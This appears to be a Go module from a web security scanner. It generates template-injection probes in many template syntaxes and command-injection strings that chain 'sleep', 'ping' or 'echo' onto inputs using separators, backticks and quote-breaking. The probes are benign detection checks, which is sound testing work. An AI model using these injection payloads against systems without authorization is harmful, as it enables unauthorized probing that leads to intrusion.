package payload

import (
	"crypto/rand"
	"encoding/hex"
	"strconv"
)

func Marker() string {
	buffer := make([]byte, 5)
	if _, err := rand.Read(buffer); err != nil {
		return "brc00000000"
	}
	return "brc" + hex.EncodeToString(buffer)
}

func number(minimum int) int {
	buffer := make([]byte, 2)
	if _, err := rand.Read(buffer); err != nil {
		return minimum + 123
	}
	value := int(buffer[0])<<8 | int(buffer[1])
	return minimum + value%minimum
}

type Template struct {
	Expression string
	Product    string
	Literal    string
}

func Templates() []Template {
	left := number(997)
	right := number(443)
	product := strconv.Itoa(left * right)
	literal := strconv.Itoa(left) + "*" + strconv.Itoa(right)
	wrappers := []string{
		"{{" + literal + "}}",
		"${" + literal + "}",
		"${{" + literal + "}}",
		"#{" + literal + "}",
		"<%= " + literal + " %>",
		"{" + literal + "}",
		"*{" + literal + "}",
		"@(" + literal + ")",
		"~{" + literal + "}",
		"#set($seed=" + literal + ")$seed",
	}
	var out []Template
	for _, wrapper := range wrappers {
		out = append(out, Template{Expression: wrapper, Product: product, Literal: literal})
	}
	return out
}

func Times(seconds int) []string {
	delay := strconv.Itoa(seconds)
	sleep := "sleep " + delay
	ping := "ping -n " + delay + " 127.0.0.1"
	return []string{
		";" + sleep,
		"; " + sleep + " ;",
		"|" + sleep,
		"||" + sleep,
		"&&" + sleep,
		"\n" + sleep + "\n",
		"$(" + sleep + ")",
		"`" + sleep + "`",
		"';" + sleep + ";'",
		"\";" + sleep + ";\"",
		"&" + ping + "&",
		"|" + ping,
	}
}

func Echoes(marker string) []string {
	show := "echo " + marker
	return []string{
		";" + show,
		"|" + show,
		"&&" + show,
		"$(" + show + ")",
		"`" + show + "`",
		"';" + show + ";'",
		"\";" + show + ";\"",
		"\n" + show + "\n",
	}
}
